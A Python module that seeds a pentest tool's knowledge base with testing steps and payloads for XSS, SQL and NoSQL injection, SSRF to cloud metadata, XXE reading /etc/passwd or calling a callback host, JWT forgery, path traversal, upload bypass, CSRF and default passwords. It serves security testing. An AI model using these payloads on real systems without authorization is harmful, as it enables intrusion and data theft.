"""Security knowledge corpus (B): 按域的可执行 technique/payload 语料。

- SECURITY_CORPUS：结构化、可执行的测试方法/载荷（补 XSS/SSRF/XXE/反序列化/JWT/业务逻辑等弱项）。
- seed_security_corpus()：幂等入库为 status='active'，供 query_knowledge 按域检索命中。
- markdown_to_items()：领域感知分块，供后续 ingest 权威语料
  （PayloadsAllTheThings / HackTricks / OWASP WSTG / MITRE ATT&CK / exploit-db）复用。
"""

from __future__ import annotations

import hashlib
import json
import re
import sqlite3
from typing import Any

from .knowledge_tagging import infer_cwe

SOURCE_ID = "source_security_corpus"
DOCUMENT_ID = "document_security_corpus_v1"
SEED_TIMESTAMP = "2026-12-21T00:00:00.000+00:00"


def _item(
    kind: str,
    external_id: str,
    title: str,
    cwe: str,
    severity: str,
    summary: str,
    *,
    domain: str,
    steps: list[str],
    payloads: list[str] | None = None,
    expected_evidence: list[str] | None = None,
    stop_conditions: list[str] | None = None,
    false_positive_notes: list[str] | None = None,
) -> dict[str, Any]:
    return {
        "kind": kind,
        "external_id": external_id,
        "title": title,
        "summary": summary,
        "cwe": cwe,
        "severity": severity,
        "payload": {
            "domain": domain,
            "steps": steps,
            "payloads": payloads or [],
            "expected_evidence": expected_evidence or [],
            "stop_conditions": stop_conditions or [],
            "false_positive_notes": false_positive_notes or [],
        },
    }


SECURITY_CORPUS: list[dict[str, Any]] = [
    _item(
        "payload", "corpus-xss-reflected", "反射型 XSS 载荷与判定", "CWE-79", "HIGH",
        "输入反射到 HTML 响应且未转义即可执行脚本；优先找搜索/回显参数。",
        domain="payload",
        steps=["定位会回显输入的参数（q/search/name/redirect）", "注入唯一标记观察反射点与上下文", "据上下文（HTML/属性/JS）选闭合载荷"],
        payloads=["<script>alert(1)</script>", "\"><svg onload=alert(1)>", "'-alert(1)-'", "javascript:alert(1)"],
        expected_evidence=["响应体出现未转义的脚本原样回显", "标记出现在可执行上下文"],
        stop_conditions=["出现 script 原样执行上下文即停"],
        false_positive_notes=["被 HTML 转义为 &lt;script&gt; 不算"],
    ),
    _item(
        "payload", "corpus-xss-stored", "存储型 XSS 写入回读判定", "CWE-79", "HIGH",
        "把唯一标记写入可持久化字段再回读，看是否原样未转义返回。",
        domain="payload",
        steps=["选可写字段（描述/评论/昵称）", "写入唯一标记 + 脚本", "回读该资源确认标记未转义持久化"],
        payloads=["XSSMARK<script>alert(1)</script>", "<img src=x onerror=alert(1)>"],
        expected_evidence=["回读响应包含唯一标记且 <script>/onerror 未被转义"],
        stop_conditions=["标记持久化即停；写后尽量复原"],
        false_positive_notes=["前端渲染才执行属 DOM 型，需浏览器验证"],
    ),
    _item(
        "payload", "corpus-xss-dom", "DOM 型 XSS 线索", "CWE-79", "MEDIUM",
        "前端用 location/hash/innerHTML 拼接输入；HTTP 层仅收集线索，确认需浏览器。",
        domain="payload",
        steps=["找 hash/参数被前端写入 innerHTML/eval 的迹象", "构造 #<img onerror> 类输入", "用浏览器实际渲染确认"],
        payloads=["#<img src=x onerror=alert(1)>", "?next=javascript:alert(1)"],
        expected_evidence=["前端把输入拼进 DOM/执行上下文（需浏览器）"],
        stop_conditions=["仅记录线索，不伪造执行证据"],
        false_positive_notes=["无浏览器复现只能记待复核"],
    ),
    _item(
        "payload", "corpus-ssrf", "SSRF 出站探测", "CWE-918", "HIGH",
        "找可控 URL/回调参数，测内网/元数据/回连是否被请求。",
        domain="payload",
        steps=["定位 url/uri/callback/webhook/redirect 参数", "指向受控回连地址或云元数据", "用响应差异/回连日志判定是否真正出站"],
        payloads=["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:PORT/", "http://<collab>/x"],
        expected_evidence=["服务端实际请求了外部/内网地址（回连命中或返回内网内容）"],
        stop_conditions=["命中回连或返回元数据即停"],
        false_positive_notes=["仅前端跳转不回连不算 SSRF"],
    ),
    _item(
        "payload", "corpus-xxe", "XXE 外部实体读取", "CWE-611", "HIGH",
        "XML 解析未禁用外部实体时可读本地文件/出站。",
        domain="payload",
        steps=["对接收 XML 的接口提交带 DOCTYPE 的实体", "实体指向 file:// 或回连", "据回显/回连判定"],
        payloads=[
            '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
            '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "http://<collab>/x">]><x>&e;</x>',
        ],
        expected_evidence=["响应包含 file:// 内容（如 root:x:）或回连命中"],
        stop_conditions=["读到文件/回连即停"],
        false_positive_notes=["实体被忽略/报错未展开不算"],
    ),
    _item(
        "payload", "corpus-deserialization", "反序列化利用线索", "CWE-502", "HIGH",
        "不可信数据被原生反序列化；需按语言构造 payload，风险高需审批。",
        domain="payload",
        steps=["识别序列化入口（cookie/隐藏字段/上传）", "按语言构造最小验证载荷", "观察命令/回连/异常差异"],
        payloads=["java: ysoserial gadget", "php: O:... 类注入", "python: pickle __reduce__"],
        expected_evidence=["出现命令执行回连或可复现类型反序列化异常"],
        stop_conditions=["证明到执行边界即停"],
        false_positive_notes=["仅解析报错不代表可利用"],
    ),
    _item(
        "payload", "corpus-sqli", "SQL 注入判定与利用", "CWE-89", "CRITICAL",
        "参数拼接 SQL；先布尔/报错差分，再 UNION/时间盲。",
        domain="payload",
        steps=["单引号/括号造语法错误", "布尔差分（真/假返回不同）", "UNION 定列数取数据或时间盲注"],
        payloads=["'", "' OR 1=1-- -", "' AND 1=2-- -", "' UNION SELECT NULL,NULL-- -", "' AND SLEEP(5)-- -"],
        expected_evidence=["报错特征/布尔差分/UNION 回显数据/时间延迟可复现"],
        stop_conditions=["取到足够证据即停，避免大批量拖库"],
        false_positive_notes=["仅 500 无库报错特征需谨慎"],
    ),
    _item(
        "payload", "corpus-jwt", "JWT 弱实现（alg=none/弱密钥）", "CWE-347", "CRITICAL",
        "JWT 校验缺陷：alg=none、可篡改载荷、弱 HMAC 密钥。",
        domain="payload",
        steps=["解码 JWT 看 alg 与 claims", "改 alg=none/删签名测是否被接受", "改角色字段重放特权接口"],
        payloads=["alg:none 无签名 token", "HS256 弱密钥爆破", "篡改 role=admin 后重放"],
        expected_evidence=["伪造/无签名令牌请求特权接口返回 2xx 业务数据"],
        stop_conditions=["普通身份拿到管理员能力即停"],
        false_positive_notes=["仅 base64 可解不算漏洞"],
    ),
    _item(
        "payload", "corpus-path-traversal", "路径穿越/空字节绕过", "CWE-22", "HIGH",
        "文件名/路径参数可逃逸目录或绕过扩展名过滤读取受限文件。",
        domain="payload",
        steps=["对文件参数注入 ../ 与编码变体", "测空字节/双编码绕过扩展名校验", "读取已知敏感文件验证"],
        payloads=["../../etc/passwd", "..%2f..%2fetc%2fpasswd", "file.md%2500.pdf", "....//....//etc/passwd"],
        expected_evidence=["响应返回目标文件内容"],
        stop_conditions=["读到受限文件即停"],
        false_positive_notes=["返回统一错误/404 不算"],
    ),
    _item(
        "payload", "corpus-file-upload", "文件上传校验绕过", "CWE-434", "HIGH",
        "仅前端校验/MIME 校验可绕；测可执行类型与路径。",
        domain="payload",
        steps=["multipart 上传脚本/双扩展名/伪造 content-type", "观察是否落库可直接访问", "测上传目录是否可执行"],
        payloads=["shell.php.jpg", "content-type image/png + 脚本正文", "svg 含脚本"],
        expected_evidence=["上传成功且返回可访问路径/内容"],
        stop_conditions=["证明可上传受限类型即停"],
        false_positive_notes=["仅存储不可访问需谨慎"],
    ),
    _item(
        "payload", "corpus-nosql", "NoSQL 操作符注入", "CWE-943", "HIGH",
        "把标量参数替换为对象操作符（$ne/$gt/$regex）改变查询语义。",
        domain="payload",
        steps=["找以 JSON 对象传参的登录/查询接口", "注入 $ne/$gt/$regex", "据返回差异判定"],
        payloads=['{"$ne":null}', '{"$gt":""}', '{"$regex":"^a"}'],
        expected_evidence=["注入后返回本不该返回的数据/绕过校验"],
        stop_conditions=["绕过/取到数据即停"],
        false_positive_notes=["参数被强制转字符串则无效"],
    ),
    _item(
        "playbook", "corpus-business-logic", "业务逻辑缺陷排查", "CWE-840", "HIGH",
        "价格/数量/优惠券/流程状态可被操纵；看是否服务端复核。",
        domain="technique",
        steps=["改数量为负/极大值、改价格为 0、重复用券", "跳过步骤/重放状态变更", "核对订单最终金额/状态"],
        payloads=["quantity=-1", "price=0", "coupon 多次使用", "跳过支付状态"],
        expected_evidence=["产生负金额/0 元订单或重复受益/越级状态"],
        stop_conditions=["证明规则被绕即停"],
        false_positive_notes=["前端限制但后端拒绝不算"],
    ),
    _item(
        "playbook", "corpus-csrf", "CSRF 缺失校验", "CWE-352", "MEDIUM",
        "Cookie 会话 + 状态变更无 CSRF token/Origin 校验时可被跨站触发。",
        domain="technique",
        steps=["确认会话依赖 Cookie", "对状态变更接口发伪造 Origin/无 token 请求", "对比有无校验的差异"],
        payloads=["Origin: http://evil", "缺 CSRF token 的重放"],
        expected_evidence=["伪造来源且无 token 的请求仍成功执行状态变更"],
        stop_conditions=["状态变更被接受即停"],
        false_positive_notes=["Bearer 头会话不受 CSRF 影响"],
    ),
    _item(
        "playbook", "corpus-race", "竞态与并发窗口", "CWE-362", "MEDIUM",
        "并发提交可致重复领取/超额；用并发请求观测是否双花。",
        domain="technique",
        steps=["选一次性/有限资源接口", "并发发送 N 个相同请求", "核对是否超额成功"],
        payloads=["并发 20 次领券/下单/兑换"],
        expected_evidence=["并发下出现超额成功/重复收益"],
        stop_conditions=["复现一次双花即停"],
        false_positive_notes=["串行成功属正常"],
    ),
    _item(
        "playbook", "corpus-open-redirect", "开放重定向", "CWE-601", "MEDIUM",
        "redirect/next/return 参数可跳外站。",
        domain="technique",
        steps=["对跳转参数填外部域名", "观察 302 Location 是否指向外站"],
        payloads=["?next=http://evil.example", "?redirect=//evil.example"],
        expected_evidence=["响应 302 且 Location 指向外部域"],
        stop_conditions=["跳转外站即停"],
        false_positive_notes=["白名单内跳转不算"],
    ),
    _item(
        "playbook", "corpus-weak-creds", "弱口令/默认口令", "CWE-521", "HIGH",
        "登录接口用常见默认/弱口令尝试。",
        domain="technique",
        steps=["对已知用户名试 admin/admin123 等常见口令", "观察是否登录成功返回令牌"],
        payloads=["admin/admin123", "admin/password", "test/test"],
        expected_evidence=["默认/弱口令登录成功并发放会话"],
        stop_conditions=["登录成功即停，不改配置"],
        false_positive_notes=["需有真实令牌/会话才算"],
    ),
]


def seed_security_corpus(connection: sqlite3.Connection) -> None:
    """幂等写入 SECURITY_CORPUS（status=active），供 query_knowledge 检索。"""

    timestamp = SEED_TIMESTAMP
    connection.execute(
        """
        INSERT OR IGNORE INTO knowledge_sources
          (id, name, kind, url, trust_level, license_note, enabled, created_at, updated_at)
        VALUES (?, '安全测试语料库(技巧/载荷)', 'internal', '', 4, '自制整理(内部)', 1, ?, ?)
        """,
        (SOURCE_ID, timestamp, timestamp),
    )
    document_payload = json.dumps(
        SECURITY_CORPUS, ensure_ascii=False, sort_keys=True, separators=(",", ":")
    )
    connection.execute(
        """
        INSERT OR IGNORE INTO knowledge_documents
          (id, source_id, title, content_hash, content_text, status, parser_version, imported_at)
        VALUES (?, ?, '安全测试语料库 v1', ?, ?, 'parsed', 'seed-v1', ?)
        """,
        (
            DOCUMENT_ID,
            SOURCE_ID,
            hashlib.sha256(document_payload.encode()).hexdigest(),
            document_payload,
            timestamp,
        ),
    )
    for item in SECURITY_CORPUS:
        snapshot = json.dumps(item["payload"], ensure_ascii=False, sort_keys=True)
        content_hash = hashlib.sha256(
            f"{item['kind']}|{item['external_id']}|{item['title']}|{snapshot}".encode()
        ).hexdigest()
        exists = connection.execute(
            "SELECT 1 FROM knowledge_items WHERE kind = ? AND external_id = ? AND version = '1.0.0'",
            (item["kind"], item["external_id"]),
        ).fetchone()
        if exists:
            continue
        item_id = f"knowledge_{item['external_id']}"
        connection.execute(
            """
            INSERT INTO knowledge_items
              (id, kind, external_id, title, summary, severity, cwe, product,
               version_range, status, version, confidence, source_id, source_url,
               document_id, content_hash, license_note, payload_json, created_at,
               updated_at, reviewed_at, reviewed_by)
            VALUES (?, ?, ?, ?, ?, ?, ?, '', '', 'active', '1.0.0', 0.7, ?, '', ?,
                    ?, '自制整理(内部)', ?, ?, ?, ?, '内置语料')
            """,
            (
                item_id,
                item["kind"],
                item["external_id"],
                item["title"],
                item["summary"],
                item.get("severity", ""),
                item.get("cwe") or infer_cwe(item["title"], item["summary"], snapshot),
                SOURCE_ID,
                DOCUMENT_ID,
                content_hash,
                snapshot,
                timestamp,
                timestamp,
                timestamp,
            ),
        )
        connection.execute(
            """
            INSERT INTO knowledge_item_versions
              (id, item_id, version, content_hash, snapshot_json, change_reason,
               created_by, created_at)
            VALUES (?, ?, '1.0.0', ?, ?, 'security_corpus_seed', '内置语料', ?)
            """,
            (f"{item_id}_v1", item_id, content_hash, snapshot, timestamp),
        )


_HEADING = re.compile(r"^#{1,6}\s+.+$", re.MULTILINE)


def markdown_to_items(
    text: str,
    *,
    source_url: str,
    kind: str,
    cwe: str = "",
    max_chars: int = 1600,
) -> list[dict[str, Any]]:
    """把一篇 markdown 按标题切成结构化知识条目（供 import_knowledge 复用）。"""

    sections: list[tuple[str, list[str]]] = []
    heading = ""
    buffer: list[str] = []
    for line in text.splitlines():
        if _HEADING.match(line):
            if heading or buffer:
                sections.append((heading, buffer))
            heading = line.lstrip("#").strip()
            buffer = []
        else:
            buffer.append(line)
    if heading or buffer:
        sections.append((heading, buffer))

    items: list[dict[str, Any]] = []
    for index, (title, body_lines) in enumerate(sections):
        body = "\n".join(body_lines).strip()
        if not body:
            continue
        body = body[:max_chars]
        item_title = (title or f"{source_url} 片段 {index + 1}")[:200]
        code_blocks = re.findall(r"```.*?```", body, re.S)
        listing = [
            line.strip()
            for line in body.splitlines()
            if line.strip()[:2] in {"- ", "* "} or re.match(r"^\d+\.", line.strip())
        ]
        items.append(
            {
                "kind": kind,
                "external_id": hashlib.sha256(
                    (source_url + item_title).encode()
                ).hexdigest()[:16],
                "title": item_title,
                "summary": body[:400],
                "cwe": cwe,
                "source_url": source_url,
                "payload": {
                    "domain": "payload" if kind == "payload" else "technique",
                    "steps": listing[:12],
                    "payloads": code_blocks[:8],
                    "source_url": source_url,
                },
            }
        )
    return items
